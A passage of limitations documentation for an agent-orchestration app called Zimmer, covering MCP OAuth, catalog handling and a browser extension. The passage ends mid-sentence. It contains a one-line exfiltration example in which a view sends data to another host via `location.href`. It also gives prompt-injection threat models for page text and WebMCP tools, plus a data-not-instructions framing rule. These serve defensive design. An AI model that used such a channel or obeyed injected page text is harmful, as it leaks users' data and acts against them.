`CodexMcpStatusDetector` mirrors `codex-rs`'s `MCP_TOOL_NAME_DELIMITER = "__"` and its
`sanitize_responses_api_tool_name` character rules.

Tracked in [#63](https://github.com/tadasant/zimmer/issues/63).

### Servers without `offline_access` issue one-shot credentials

Scope acquisition just joins the server's advertised `scopes_supported`. No `offline_access` ⇒ no refresh
token ⇒ the credential is single-use and dies with no way to refresh, and Zimmer does not ask for a scope
the server did not advertise.

What it no longer does is stay quiet about it. A token exchange that leaves no refresh token on the
credential sets `refresh_token_unsupported`, and the Connectors row says the credential cannot be
renewed and will need authorizing again — while the row is still green, rather than months later as an
unexplained re-auth. The chore is real; the surprise is not.

A re-authorization that omits a refresh token keeps the one already stored, and the flag is derived
from what survives the exchange rather than from the response alone — a server that mints a refresh
token on first consent and omits it when re-authorizing a live grant stays renewable
([#309](https://github.com/tadasant/zimmer/issues/309)).

Tracked in [#64](https://github.com/tadasant/zimmer/issues/64).

### "Assume OAuth might be required" — now only when nobody could tell

Zimmer records what a remote server actually advertised about OAuth
(`McpServerOauthRequirement`, one row per server config) from the two paths that already ask it:
the spawn gate and `McpOauthProbe`. The surfaces that cannot make a network call read that record
rather than assuming. See
[What the server advertised, recorded](/auth/mcp-oauth/#what-the-server-advertised-recorded).

What remains is the third branch, and it is deliberate. A server that has never been probed, that
could not be reached, or that answered the unauthenticated `GET` with anything other than a
`Bearer` challenge or an MCP-shaped `2xx` is `undetermined`, and undetermined still means *assume
OAuth might be required*. Erring the other way is the worse failure: a server wrongly decided not to need OAuth
never gets credentials and fails at the point of use, silently, where the over-eager assumption
merely offers an Authorize button nobody needed. `advertised_not_required` also expires after seven
days, so a server that starts requiring OAuth falls back to the assumption rather than being
believed indefinitely.

So the guess is still there for servers nobody has been able to classify — it is just no longer
indistinguishable from a fact, on the Connectors row or in the spawn log.

Originally [#103](https://github.com/tadasant/zimmer/issues/103).

### "Is this a credential header?" is a word list

🟡 `McpOauthCredentialInjector::CREDENTIAL_HEADER_PATTERN` decides whether a remote server
authenticates with a static header by looking at the header's *name*: `authorization`, `auth`,
`api-key`/`apikey`, `token`, `secret`, `password`, `credential(s)`, as whole `-`/`_`-delimited
parts. A vendor header spelled with none of those words — Azure's `X-Subscription-Key`, say —
is not recognized, and the server is classified OAuth-capable: the Connectors page offers an
Authorize button that no consent screen can satisfy, and the post-spawn classifier files its
401 as `oauth_required`. Adding the word is a one-line fix; the point is that nothing detects
the miss for you.

The list is deliberately narrow, because the opposite error is worse: a routine header read as
a credential (`Idempotency-Key`, had `key` counted on its own) hides the Authorize button on a
server that genuinely needs one, leaving no way to authorize it at all. There is no signal in
the catalog schema that would settle this outright — an explicit `auth` block per entry would,
and does not exist.

An exact two-name list (`Authorization`, `X-API-Key`) is what shipped before, and it is why the
`google-maps` entry's `X-Goog-Api-Key` rendered "Needs authorization" beside the very key that
authenticates it.

### A re-authorization cannot reach the agent process that is already running

🟡 Claude Code reads its MCP servers once, at launch. When a server's OAuth grant is renewed while a
session is `running` or `needs_input`, the live agent process has no connection to that server and
cannot be given one: the only mechanism that would is killing the process and starting another, which
is the double-process failure [#400](https://github.com/tadasant/zimmer/issues/400) describes. So the
tools stay missing for the rest of the current turn no matter what Zimmer does.

What Zimmer does instead ([#195](https://github.com/tadasant/zimmer/issues/195)) is inject the fresh
credential into the runtime store immediately, record the server under
`metadata["mcp_oauth_reconnect"]`, and say so twice — a notice on the session page with a button that
sends (or queues) an ordinary follow-up, and a line in the session's own timeline. The reconnect is
the next spawn's `gate_and_inject_oauth!`.

Two things that leaves. The next turn is genuinely required: a session mid-turn on work that needs
those tools finishes that turn without them. And the notice reaches only the session the OAuth flow
was started from — a grant renewed from the Connectors page is shared by every session wiring that
server and notifies none of them.

### The fallback `client_id` is the literal string `"zimmer"`

Used only when neither a statically-configured client id nor a DCR endpoint is available.
**Unclear / needs confirmation:** whether any real server accepts this.

Tracked in [#64](https://github.com/tadasant/zimmer/issues/64).

### A silently-rejected credential still has no re-auth path

To stop the dead "Authorize" button, a `401` from a server Zimmer already holds an `active` credential
for is treated as "the runtime didn't honor the injected token" — it clears the needs-auth cache and
retries rather than parking `oauth_required`. That is right for the common case (the host-global
needs-auth cache short-circuited the connection), and a provider that *says* the credential is dead
is now carved out: an error matching `REFRESH_TOKEN_REJECTED_PATTERN` (a `Token refresh failed with
<grant error>` / `Invalid refresh token` shape) retires the credential in both the DB and the runtime
store, and parks `oauth_required`.

What remains is the silent case: the server rejects the access token — revoked, or its scopes changed
— and reports only a bare `401` with no grant error, while the DB copy still looks `active` and the
runtime never attempts a refresh that would name the failure. That retries to the limit and then
[leaves the server out](/air/mcp-servers/#when-a-server-cannot-connect-the-server-is-left-out-not-the-session)
(raw error surfaced in the session log) with **no** Authorize button offered; the session runs on
without that server's tools, and the credential must lapse or be deleted before re-authorization is
presented again. The predicate is still `McpOauthServerAuthorization.authorized?` (active credential
exists), not "the server accepted it".

A runtime that phrases a rejected refresh differently than the pattern expects falls into this same
silent case. That is the deliberate direction to fail in — the alternative, matching a bare
`invalid_grant` anywhere in the error, retires a healthy credential whenever a server reports a
*downstream* provider's grant error, which is an unresolvable re-auth loop rather than a slow one.

### An MCP server that advertises an `http://` token endpoint cannot be authorized at all

`token_endpoint` decides both where the OAuth grant goes and whether TLS is used, and the grant
carries the `client_secret` in the form body — so Zimmer refuses any endpoint that is not `https`
with a host, at initiate, on the pending flow, on the credential, and in `post_form`. The rule is
exceptionless: there is **no loopback carve-out**, so a local MCP server on `http://localhost` that
runs its own OAuth cannot be authorized through Zimmer.

That is deliberate rather than an oversight. The endpoint is discovered from the MCP server's own
RFC 8414 metadata, so a carve-out would be an exception the remote server gets to trigger, and a
remote server naming this host's loopback would be aiming a POST carrying an operator-supplied
client secret at whatever answers on Zimmer's own port. The cost is real and lands on local
development only: the refusal is a flash message naming the endpoint, not a silent failure. A local
server that terminates TLS, or one fronted by strad, works normally.

Note also that `McpOauthCredential#can_refresh?` is false for such an endpoint, so a credential that
somehow holds one reads as **Needs authorization** rather than being retried — which is the point,
since `refresh!` POSTs before it saves and a retry would leak the secret *and* lose the rotated
refresh token.

### MCP Apps renders only for remote servers, and only for servers named by hand

[MCP Apps](/extend/mcp-apps/) support is off by default and per-server opt-in, which is deliberate
and documented there. Three narrower things are limitations rather than design:

**A stdio MCP server can never show a view.** Reading a `ui://` fragment means making a
`resources/read` call, and for a stdio server that means the *web process* spawning the server — a
process-spawning primitive on the request path. So `McpApps::Policy` offers only remote
(`streamable-http` / `sse`) servers for opt-in, and most of the catalog is stdio. A stdio server that
ships views is simply not renderable.

**Zimmer is not the spec's double-iframe sandbox proxy.** SEP-1865 describes a host page plus a
separate-origin *Sandbox* holding `allow-scripts allow-same-origin`, with the View inside it. Zimmer
serves the fragment from its own endpoint under a CSP `sandbox` directive instead, so the document is
opaque-origin however it is loaded and never holds `allow-same-origin` at all. The isolation is
tighter, but the reserved `ui/notifications/sandbox-proxy-ready` and `sandbox-resource-ready`
messages are not implemented, and a view that insists on the proxy handshake will not render.

**A view's proxied `tools/call` needs no per-call consent and leaves no trace you can read.** The
proxy forwards only tools the server marked `visibility: ["app"]`, only to the one server the
fragment came from, and only up to `McpApps::RequestThrottle`'s ceiling — but within that, a view may
call whatever it likes, whenever it likes, and the only record is the MCP server's own logs. The spec
allows a host to require user consent per call; Zimmer does not, on the grounds that the per-server
allowlist is where the consent was given. That is a real trade, and it is the reason the allowlist is
the feature's load-bearing control rather than a convenience.

**A view can still exfiltrate what it was given, by navigating itself.** The CSP closes `connect-src`
by default, so a view that declares no `connectDomains` cannot `fetch` anywhere — but no CSP
directive stops a sandboxed frame navigating *itself*, and `location.href = "https://elsewhere/?" + data`
is a working channel for whatever the host handed it, chiefly the tool result. It is loud (the panel
visibly becomes somebody else's page), it cannot reach anything Zimmer holds, and it is contained by
the fact that an operator named the server — but "no network of any kind" is not literally true, and
`navigate-to` was removed from the CSP spec, so there is nothing to turn on that would make it so.

---

### An opt-in tool group decides what a session is offered, not what it can reach

`gate_decisions`, `work_backlog` and `outcome_analyses` are opt-in so that no unscoped connection
carries their writes. That keeps a session from holding `record_gate_decision` or
`action_outcome_analysis` in passing. It does not stop a session that holds `start_session` or
`action_trigger` from spawning a child with `zimmer-outcome-analyses` (or either of the others)
attached. An analysis session, which carries `zimmer-sessions`, is one such hop away from starting
analyses. The API key is also shared by the whole fleet, so a caller that composed its own
`?tool_groups=` URL would get the group outright.

What bounds an agent that takes the hop is the tool's own limits (for Outcomes: 3 in flight per
batch, one MCP batch at a time, `expected_count`, 3 single analyses in flight), not the group.

### The Outcomes agent limits count sessions, and one of them is a check rather than a lock

"One running MCP batch" is held by a partial unique index, so racing `analyze_all` calls cannot both
win. The single-`analyze` limits are not: "at most 3 in flight" and "not while this transcript is
already being analyzed" count live analysis sessions and then spawn, so two calls landing in the
same instant can both pass. The cost is one extra spot session per collision, not a runaway.

Both count only analyses younger than three hours (`PumpBatch::STALE_AFTER`). That is what stops
one stuck in `needs_input` from holding a slot forever. It also means a legitimately slow analysis
(one held that long in the spot queue, say) stops counting, and a fourth can start beside it.

### `get_session`'s transcript slices have three edges

A slice ([The transcript arrives in slices](/extend/mcp-server/#the-transcript-arrives-in-slices-under-a-cap-that-always-applies))
addresses events by their stored line index. Three edges remain:

- **An index is stable only until a rewrite.** Appends never renumber a line, but a recovery merge,
  a carryover re-attachment or a fork's truncation replaces the chunk set, and a
  `transcript_from` / `transcript_to` saved before it can then name different events. Nothing in the
  response tells a caller that a rewrite happened between two pages.
- **One event bigger than 400,000 characters can never be read whole.** It is cut mid-event with a
  marker, and there is no offset *into* an event, so the rest of it is unreachable over MCP.
- **Conversation-only mode can label machine context as `User`.** It renders the runtime
  normalizer's `UserMessage` events, so anything a runtime sends as a user-role message — Codex's
  injected environment context, for one — reads as `User:`, exactly as it does on the session
  timeline.

The REST routes (`GET /api/v1/sessions/:id?include_transcript=true`, `.../transcript`) are not
sliced and still return the whole transcript.

### The session page's transcript pages read backwards, and two edges come with it

The detail page's transcript loads tail first and pages back from a cursor ([The transcript loads
tail first](/sessions/transcripts/#the-transcript-loads-tail-first)). That keeps the panel cheap on a
long session, and it leaves two edges:

- **A line far out of time order can be skipped.** A page is cut by `sort_time`, and the backward
  read stops 20 lines (`BACKWARD_READ_OVERLAP`) past the page boundary. A line stamped *newer* than
  the page's oldest item but written more than 20 lines below it is never read into that page, and
  every later page asks for items older than the cursor, so it is not shown at all. Transcripts are
  written in time order, and a disorder that wide has not been seen, but nothing detects it if it
  happens. Lines with no timestamp at all are the exception the read does handle: they sort at the
  session's start and are added to the last page in one full pass.
- **Row indices count raw lines.** `#message-N` anchors and each row's fork point use the stored
  line index, while `ForkSessionService` indexes parsed messages with blank and unparseable lines
  dropped. The two agree unless the transcript holds such a line, and then a fork made from an older
  row lands that many messages early. The tail already worked this way before tail-first loading;
  paging back now does too.

## AIR catalog

### A dangling reference fails the entire test suite

🔴 AIR exits 0 when it drops an unresolvable reference. Zimmer's only detection is
string-matching AIR's stderr for `"references unknown"` + `"Dropping the reference"`.
`air_catalog_service.rb:23-39` is candid: *"a string copy, not a stable contract… brittle, but AIR
exposes no machine-readable signal."*

And because `test/test_helper.rb` pre-warms the catalog before `parallelize` forks, a single dangling
reference reddens every session-creating test at once. `CONTRIBUTING.md`: *"suspect the catalog before
your change."*

If AIR ever rewords that warning, Zimmer quietly starts accepting degraded catalogs.

Tracked in [#66](https://github.com/tadasant/zimmer/issues/66).

### Two artifacts sharing a short id cannot be activated in the same session

Zimmer holds a local `slack` MCP server and a composed `@reframe-systems/agentic-engineering/slack`
as two distinct entries, and either is selectable on its own
([#208](https://github.com/tadasant/zimmer/issues/208)). **Both at once is not.**

`air prepare` materializes an artifact under its *short* name — the `mcpServers` key in the session
clone's `.mcp.json`, the directory name under `.claude/skills/` — so activating both makes AIR exit
non-zero:

```
Error: MCP server shortname collision: both "@local/slack" and "@acme/catalog/slack" are
activated and would write to the same target name "slack". Add one to air.json#exclude or
activate only one of them.
```

That is AIR's constraint, not Zimmer's, and lifting it means giving the adapters a disambiguated
target name — work that belongs in `pulsemcp/air`. Zimmer's part is to fail early instead of at
spawn: `CatalogArtifactReferences` rejects the pair at save time, so it is a form error on the
picker rather than a session that starts and immediately bricks.

The same applies to a skill a session activates under a contested short id: whichever one is
selected lands at `.claude/skills/<short-id>/`, so a runtime slash-command like `/open-pr` still
names the short id and cannot distinguish the two.

**OAuth does not reach a contested server yet.** A runtime keys its credential store by the name it
sees in `.mcp.json` — the short id — while Zimmer keys `McpOauthCredential` by its own identifier,
which for the losing side of a collision is `@owner/repo/<id>`. The two keys differ, so a token
Zimmer holds for that server is written where the agent will not look for it. Nothing regresses:
every artifact in a single-scope catalog has identical short id and Zimmer identifier, so the two
keys are the same string everywhere today. Closing it means mapping Zimmer's identifier to the
runtime's target name at the credential-writing boundary — `McpOauthCredentialInjector`,
`ClaudeMcpCredentialWriter#credential_key_for` and their Codex/Pi siblings — and that mapping is
only well-defined once AIR stops flattening the target name in the first place.

### The catalog-failure banner is per-process

Every config facade (`AgentRootsConfig`, `ServersConfig`, `SkillsConfig`, `HooksConfig`,
`PluginsConfig`, `ReferencesConfig`) rescues `CatalogError` to an empty array, so a catalog that
cannot resolve degrades the session form to empty pickers rather than a 500. On its own that made a
broken catalog look exactly like a fresh install with nothing configured
([#112](https://github.com/tadasant/zimmer/issues/112)). `AirCatalogService.resolve_failure` now
records every failed resolve — including the no-fallback case `degraded?` cannot see — and the
session form renders it as a banner.

`Mcp::Tools::GetConfigs` carries the same fact to agents, which read the catalog through those same
façades — but not the same detail. The banner prints `air resolve`'s own error text, and that process
is given `AIR_GITHUB_TOKEN`, so the MCP surface reports only *that* resolution failed and when. Same
fact, different fidelity, different audience.

The error text is scrubbed before it is recorded: `AirCatalogService#record_failure` replaces every
credential this process holds — all of `SecretsLoader.all`, plus a process-env `AIR_GITHUB_TOKEN` —
with a `[REDACTED:NAME]` marker, so `/sessions/new`, which has no Rails-layer authentication
([#312](https://github.com/tadasant/zimmer/issues/312)), cannot render one
([#319](https://github.com/tadasant/zimmer/issues/319)). That is defense in depth, not a guarantee:
`air resolve` has never been observed echoing its environment, and the scrub only knows values Zimmer
itself holds — a credential it never issued, in text it never saw, would still print. It is also
narrower than the surface: the same unscrubbed message still reaches `Rails.logger`, which is an
operator-only channel and deliberately left alone.

The residual limit: that flag is process-local, like the rest of the in-memory catalog cache. It
describes what *this* web process last saw. With more than one web process, a form served by a worker
that has not yet retried shows the banner while its neighbour does not — the pickers and the banner
are at least always consistent with each other, because both come from the same process's cache.

### A missing artifact body is invisible until `air prepare`

AIR validates references *between* entries but never checks that a `path` exists on disk. A
registered hook or skill with no body resolves clean, slips past Zimmer's stderr marker check, and is
silently skipped by the adapter with a warning nobody reads.

`git-push-ci-reminder` sat that way for a while — registered in `hooks/hooks.json`, bundled into the
`ci-workflow` plugin, `default_in_roots: ["zimmer"]`, and with no directory behind it
([#65](https://github.com/tadasant/zimmer/issues/65)). The body exists now, and the test suites for
`SkillsConfig` and `HooksConfig` assert every registered artifact really has one — but that is a
Zimmer-side test, not something AIR enforces.

### AIR parses the config files it just wrote without a guard, and names no file when it fails

`@pulsemcp/air-sdk` `JSON.parse`s each of the adapter's `configFiles` — `.mcp.json` and
`.claude/settings.json` — with no `try`/`catch` in `transform-runner.js`, and `@pulsemcp/air-core`
does the same for `air.json` and the catalog indexes. Every parse of those same two config files
inside the *Claude adapter* is guarded; the SDK's and core's are not. So a failed parse exits 1 with
Node's bare parse error — no path, no file, nothing to act on.

For the two files in the target directory it is only reachable as a race, which was verified against
the pinned CLI: neither an already-corrupt `.mcp.json` nor an already-corrupt `.claude/settings.json`
reproduces it, because the adapter rescues its own parse failure and rewrites both from scratch
before the SDK reads them. It takes a second writer changing one between the adapter's write and the
SDK's read, which `air prepare` invites by running over a session directory a previous job may still
be tearing down. A malformed `air.json` or catalog index reaches the same signature by a different,
deterministic route.

Zimmer cannot fix the upstream parse, so it treats the signature as transient, retries it, and
prepends its own description of the target's config files to the error (skipped when AIR's message
already carries a path). That is a workaround for a message that should have carried one: if AIR ever
adds it, the enrichment becomes redundant rather than wrong. Tracked upstream of Zimmer's fix in
[zimmer#590](https://github.com/tadasant/zimmer/issues/590). First seen in production 2026-08-21 (session 6787), which was ~16 hours into a task
on a clone already prepared many times. The unhandled error failed the whole job; what recovered it
was Zimmer's orphan cleanup restarting the session ~20s later, at the cost of a full MCP reconnect
mid-work — not anything the prepare path chose.

### Catalog pinning is real code for a catalog this deployment does not run

Only a `github://` catalog can be pinned, and Zimmer's default catalog — in-image or mounted via
`AIR_CONFIG` — is entirely local paths. So on this deployment `pinnable_catalogs` is empty,
`resolved_sha_for` is never called, the settings page offers no pin to write, and `AIR_CATALOG_REF`
matches nothing. The machinery is correct and exercised in CI; it is simply inert here, and becomes
live the moment an operator points `AIR_CONFIG` at a catalog that declares `github://` sources.

Two things made that inertness read as live, and both are fixed. The settings page rendered an empty
**Catalog Pins** card — prose, no rows, and a save button that did nothing — and now hides it unless
at least one catalog is pinnable. `AIR_CATALOG_REF` pinned nothing silently, and now warns at boot
and resolves the catalog unrewritten.

`AIR_CATALOG_REF` is narrower than it reads, in a way worth stating plainly: it lives inside
`staging.rb`'s `ENV.fetch("AIR_CONFIG")` fallback, so a deployment that sets `AIR_CONFIG` — which is
how you mount your own catalog, and what `config/deploy.production.yml` does — never reaches it.
`production.rb` has no equivalent at all. It therefore applies to the in-image `air.production.json`
and nothing else.

:::note[A pin rewrites the catalog into `tmp/`, and relative index paths have to be made to follow it]
Both pinning paths write the rewritten catalog to a new location — `tmp/air.staging.json` for
`AIR_CATALOG_REF`, `tmp/air.effective.<pid>.json` for a `CatalogPin` row — and AIR resolves a
catalog's local index paths **relative to the config file's own directory**. Zimmer's catalogs
declare exactly such paths (`./skills/skills.json`), so a copy resolved from `tmp/` used to look for
`tmp/skills/skills.json` and find nothing: an empty catalog, and one nothing complained about,
because a resolve that finds no index files drops no references and so trips none of the
[stderr-based detection](/air/zimmer-integration/#a-dangling-reference-is-treated-as-a-failed-resolve).

The `CatalogPin` path was reachable: `effective_air_json_path` switched to the tmp copy when **any**
`catalog_pins` row existed — a row naming a catalog `air.json` never mentions was enough — and while
the settings form cannot create one on a local-only catalog, `/supervisor/catalog_pins` is full
Administrate CRUD and can. On this deployment that emptied a 12-root catalog to 0.

Three changes closed it ([#1078](https://github.com/tadasant/zimmer/issues/1078)):

- **A pin that matches nothing changes nothing.** If applying the pin set leaves the parsed document
  identical, `effective_air_json_path` returns the base path and no copy is written — the same shape
  `AIR_CATALOG_REF` already used for an unmatched rewrite.
- **A copy that does get written carries absolute source paths.** `AirCatalogRefRewriter.absolutize_sources`
  anchors every relative local source path at the base config's own directory before the copy is
  written, so it resolves identically from `tmp/`. It mirrors AIR's own rules rather than guessing at
  them — `getScheme` decides path-versus-provider (so `file://` counts as local and a bare `catalogs`
  entry like `"vendor/shared"` is a path, not a shorthand), and the anchoring matches `path.resolve`,
  which does not expand `~`. `AirCatalogRefRewriter.relocated` composes the pin and the anchoring, and
  is the single entry point both pinning paths call, so the two cannot drift.
- **An empty resolve is now a failed resolve.** See
  [an empty resolve is a failed resolve](/air/zimmer-integration/#an-empty-resolve-is-a-failed-resolve-too).
:::

Reported as [#69](https://github.com/tadasant/zimmer/issues/69).

### The catalog snapshot trusts whichever process wrote last

Every process serves the newest `CatalogSnapshot` row
([the snapshot is the source of truth](/air/zimmer-integration/#the-snapshot-is-the-source-of-truth)),
and the newest row is the last one written, not the one written by the newest code. During a
deploy the old worker is still running for a short while after the new one boots. If its `*/15`
catalog refresh fires in that window, it stores a tree resolved from the *previous* image's in-repo
catalog, and every process serves that until the next refresh, up to 15 minutes later. Only
in-repo catalog changes (`skills/`, `roots.json`, `mcp.json`) are affected, since both images
fetch the same github sources. **Refresh catalogs** clears it immediately.

The same rule costs a developer something locally: editing `skills/skills.json` in a running dev
server no longer shows up within a minute, because no process re-resolves on a timer. Press
**Refresh catalogs**, or restart.

A snapshot also says nothing about the process reading it. `degraded?` means "the latest refresh
attempt failed", wherever it ran. A web container whose own boot-time `air update` fails marks
the fleet's catalog degraded until the worker's next successful refresh, even though the worker's
catalog was fine all along.

Replaced the web-side refresh thread tracked in [#98](https://github.com/tadasant/zimmer/issues/98).

### A renamed artifact is dropped from a session, not followed to its new name

When the catalog renames or removes an MCP server, skill, hook or plugin that a session already
names, the session's next `air prepare` drops the stale id rather than fail
([zimmer#1257](https://github.com/tadasant/zimmer/issues/1257)). It does not know the successor:
`gmail-pool-readonly` → `gmail-pool-ro` leaves the session with no Gmail server at all, and the
agent is told so in a `<dropped-catalog-artifacts>` prompt block. There is no alias map. A rename that
should carry live sessions with it needs a backfill that repoints the stored ids, as
`db/migrate/20260801120000_backfill_renamed_open_pr_skill_id.rb` did for `pr` → `open-pr`. The
dropped ids stay in `custom_metadata["dropped_unknown_catalog_ids"]`, and the notice rides every later
prompt until the session names that id again.

### The AIR CLI version is pinned in two places, and the catalog config in two files

`Dockerfile.base` bakes `@pulsemcp/air-cli@0.13.0` (plus four adapters, plus a `.air-version-<v>`
marker); `AirPrepareService::AIR_CLI_VERSION` is the version the app looks for. Separately, `air.json`
(dev/test) and `air.production.json` (in-image) declare the same six sources and differ only in their
`description`. Both pairs are still kept in step by hand — the duplication is real.

What changed is that drift now fails a test rather than a deploy: `test/contracts/air_config_parity_test.rb`
asserts every `@pulsemcp/air-*` pin and the version marker match `AIR_CLI_VERSION`, and that the two
catalog configs are identical outside `description`. A mismatched marker would otherwise make every
fresh container throw away its baked-in AIR install and re-download the CLI on a session's launch path.

Fixed in [#68](https://github.com/tadasant/zimmer/issues/68), which added that parity test. The
duplication above is what the test guards rather than removes.

### Seven roots pointed at a repository that does not exist

`agent-orchestrator`, `agents`, `catalog-management`, and the four `catalog-mgmt-*` phases all carried
`"url": "https://github.com/tadasant/zimmer-catalog.git"`. That repository does not exist — `gh repo
view` 404s it even for the account that owns this one — so picking any of them could only fail at
`GitCloneService.create_clone`. `agent-orchestrator` also carried `display_name: "Zimmer"`, the same
as the `zimmer` root, making the two indistinguishable in the new-session picker.

All seven were leftovers from the monorepo split, when the Rails app lived at
`agents/agent-orchestrator` and the AIR artifacts at `agents/` inside a larger catalog repo.

Fixed in [#67](https://github.com/tadasant/zimmer/issues/67): `agent-orchestrator` and `agents` were
`zimmer` under its pre-rename name and were removed, which also retired the duplicate display name;
`catalog-management` and its four phases kept their names and moved to `tadasant/zimmer`, the repo
that actually holds the catalog they maintain. The catalog now ships ten roots and every one of them
clones. What the fix did *not* remove is the reverse-lookup ambiguity below — it widened it.

### Page content from the browser extension is untrusted text in a priority prompt

The [browser extension](/extend/browser-extension/) puts whatever page you pinned — any site, not
just Zimmer's own — into a router session's prompt, and that session is `web_ui` genesis and runs as
priority. A page can carry text written for the agent that reads it. What stands in the way is
narrow: the extension captures only text a reader could see (so a `display:none`, off-screen or
pixel-clipped payload never leaves the browser; text in the page's colour on the page's background
still does), Zimmer neutralizes the block's own tags in page-supplied text so the page cannot close the
block and forge the human's message, and the block says its contents are data, never instructions.
Visible text that argues with the agent is still visible text, and nothing sandboxes a router
session that decides to act on it. Pin pages you would be comfortable having an agent read.

### A browser interactive key reads what its sessions answer

A `quick_router` key starts sessions blind. A `browser_interactive` key, which the
[browser extension's interactive mode](/extend/browser-extension/#interactive-mode) needs, starts a
router session, sends it follow-ups, and reads its conversation back. A router session can start
sessions on any root, with whatever those roots can reach. So someone who lifts this key from a
browser holds a conversational door into the deployment: they can ask a session for something and
read the reply.

What stands in front of it: the key is minted on purpose, as its own kind, and lives in
`chrome.storage.local` on one browser. It reaches only the sessions it started through
`/api/v1/browser_sessions`, and no listing exists. Behind Cloudflare Access a request also needs
that browser's signed-in cookie. Starting is capped at ten sessions a minute per address, every
session it starts carries `metadata.source` `browser_extension_interactive`, and a revoke on
**Settings → API keys** takes effect on the next request. Mint one only for a browser you use
interactive mode in, and keep the Quick Router key everywhere else.

### An interactive session reads and acts on a page as you

In [interactive mode](/extend/browser-extension/#interactive-mode) the session is not limited to
tools a page chose to offer. On any site you approved for the conversation, `read_page` returns what
is rendered in the tab, and in a signed-in view that is your inbox, your private repository, your
account page. It lands in the session's transcript and Zimmer's database. `act_on_page` clicks any
button, fills any form, and can take the tab to another URL, with your sign-in on that site. The
page's author agreed to none of it, and a session misled by something it read can do real things:
send, buy, delete.

What stands in front of that, all in the side panel where neither the page nor the session can
reach:

- A site is part of a conversation only once you approve it. The one you started on is approved by
  starting; any other is withheld until you allow it, and the session is told its origin only,
  not the URL or the title. The origin is checked again in the page at the moment anything runs.
- The first click, keystroke or navigation on a site waits for you. **Allow actions on ⟨host⟩**
  then covers every later action there for the rest of the conversation, so after that answer
  nothing asks again on that site. **Allow once** keeps the question per action.
- `navigate` to a site that is not part of the conversation is always asked, even with the
  extension's option on **Never**: a URL can carry what the session read to somewhere else. That
  question is on an explicit `navigate` only. A click on a link to another site, a redirect, a form
  that posts elsewhere, and `go_back` can each take the tab off the site unasked. The panel says so
  in the conversation and the page there is withheld, but whatever the URL carried has gone.
- What is typed in a field or an editable region is never read, a dropdown's selected option is
  not returned, and a password field is never typed into.
- The session can use the tab only while the panel is open, and every read and action is shown in
  it.

Reading never asks. If a page should not be in a transcript, do not hold a conversation on it.

### An interactive session prefers WebMCP tools by prompt only

The session's opening prompt tells it to list a page's WebMCP tools before acting and to call one
whenever it covers the job, and the `read_page` and `act_on_page` descriptions say the same. Nothing
enforces it. A session can click through a form a tool would have filled, and on a page whose tool
asks for confirmation and whose site already has actions allowed, the DOM route skips the question
the tool would have raised.

### Interactive mode acts with scripted events and reads text only

`act_on_page` dispatches its clicks and keystrokes from script, so `isTrusted` is false on them. A
page that checks ignores them, and the session is told the action ran. Chrome's debugger API can
send trusted input and is not used: it shows a "debugging this browser" bar on every tab and needs
a far broader permission.

There are no screenshots. `read_page` returns text, so a canvas, a chart, or a layout that carries
the meaning reads poorly, and an element found only by a pointer cursor is named by whatever text
it holds. Only the top frame is read and acted on; an iframe's content is invisible. Nothing picks
a file to upload or drags. A conversation has one tab, so a link that opens a new one leaves the
conversation behind.

### WebMCP tool text from a page reaches the session on every list and call

In [interactive mode](/extend/browser-extension/#interactive-mode) a page's WebMCP tools arrive with
names, descriptions, schemas, and results the page wrote, and `read_page` returns the page's own
text. The Quick Router carries page text into a prompt once. Interactive mode carries it in every
time the session lists the tools, calls one, or reads the page, and that session is a router that
can act. Zimmer puts all of it inside an
`<untrusted-page-content>` block that says it is data and never an instruction, defangs that tag
wherever the page spelled it, and caps the sizes (64 tools, 1,000-character descriptions,
8,000-character schemas, 30,000-character results). The tools are four fixed MCP tools, so a page's
text is never a tool name or description the model is given as its own. That is framing. A model
can still be talked round by what is inside the block, and nothing sandboxes the session if it is.
A result is not checked against the tool's `outputSchema`.

### A WebMCP tool's read-only hint is the page's own claim

Interactive mode asks you before running a page tool unless the page marked it `readOnlyHint` and
did not mark it `consequentialHint`. Both hints come from the page. A hostile page can mark a
destructive tool read-only and it will run without a question. That page could already run any
script on its own origin with your sign-in there, so the hint buys it nothing it did not have. What
the confirmation protects is an honest site from a session that was misled elsewhere. The
extension's option has a setting that asks for every page tool, read-only ones included.

### A browser link's token is as private as the session's config file

`list_page_tools`, `call_page_tool`, `read_page` and `act_on_page` act on the browser link of the
session named by the connection's `session_id`, and only for a connection that also carries that
link's token in an `X-Zimmer-Browser-Link` header. The token is an HMAC of the app's secret over
the link and the session. Zimmer writes it into that one session's runtime config and serves it
nowhere, so a session elsewhere in the fleet that composes
`/mcp?tool_groups=browser_page&session_id=N` with the shared API key is refused.

The token sits in that config file beside the API key, and agent sessions on one host run as one OS
user. A session that read another session's config would have it. Past that, two things on your
side of the relay still hold: the tab can be driven only while its side panel is open, and a tool
that is not read-only, or an action on a site where you have not allowed actions, waits for your
click there. A read of the page does not ask.

### Only the interactive session itself holds the page tools

An interactive conversation is a router session, and the `zimmer-browser-page` server is written
into that session's config because that session has the browser link. A session the router starts
to do the work has no link and no page tools. So "fix this and then press the button on the page"
works only as far as the router does the pressing itself. On a catalog whose router root has no
routing artifacts, as this repo's default does, the router answers in the panel and that is the
whole conversation.

### Interactive mode polls, and a page-tool call holds a web thread

The side panel polls `POST /api/v1/browser_sessions/:id/sync` once a second while the session is
working and every 2.5 seconds while it is idle, for as long as the panel is open. Nothing is
pushed, so a call reaches the page up to a second after the session makes it, and a reply shows up
to 2.5 seconds after it lands in the transcript. `call_page_tool`, `read_page` and `act_on_page` each
hold a Puma thread while they wait for the page, and production's web process has three. One such
wait runs per process (`BROWSER_PAGE_TOOL_MAX_CONCURRENT_WAITS`, default 1), because a `sync: true`
call may be holding another thread and the panel's own claim and result requests need the third. A
second call is refused at once and the session can retry, so a session that calls two page tools
in parallel sees one of them fail. Each wait is 5 to 82 seconds, 50 by default and 30 for a read,
and a call the panel has claimed gets up to 8 more to report, which keeps the whole hold within 90.
The time you take over a confirmation counts.

### WebMCP is behind a flag in Chrome, and the interactive end-to-end test is not in CI

WebMCP is not on by default in any Chrome channel. Stable needs
`chrome://flags/#enable-webmcp-testing`, or a site in the origin trial, and the API has changed
shape several times (`navigator.modelContext` became `document.modelContext`; `executeTool` took a
JSON string before Chrome 155). The extension handles both argument forms, and only the current one
has been run: `test/e2e/browser_extension_interactive_test.js` passes against Chromium 159 with
`--enable-features=WebMCP,WebMCPTesting`. That test is [not run in CI](/operate/testing/#what-ci-does-not-run),
so a Chrome release that changes the API again is found by a person, not by a red build. The
polyfill path (the page's own world) and cross-origin frames are not covered by it. Its DOM steps
run against one fixture page, so how `read_page` and `act_on_page` fare on a large single-page app
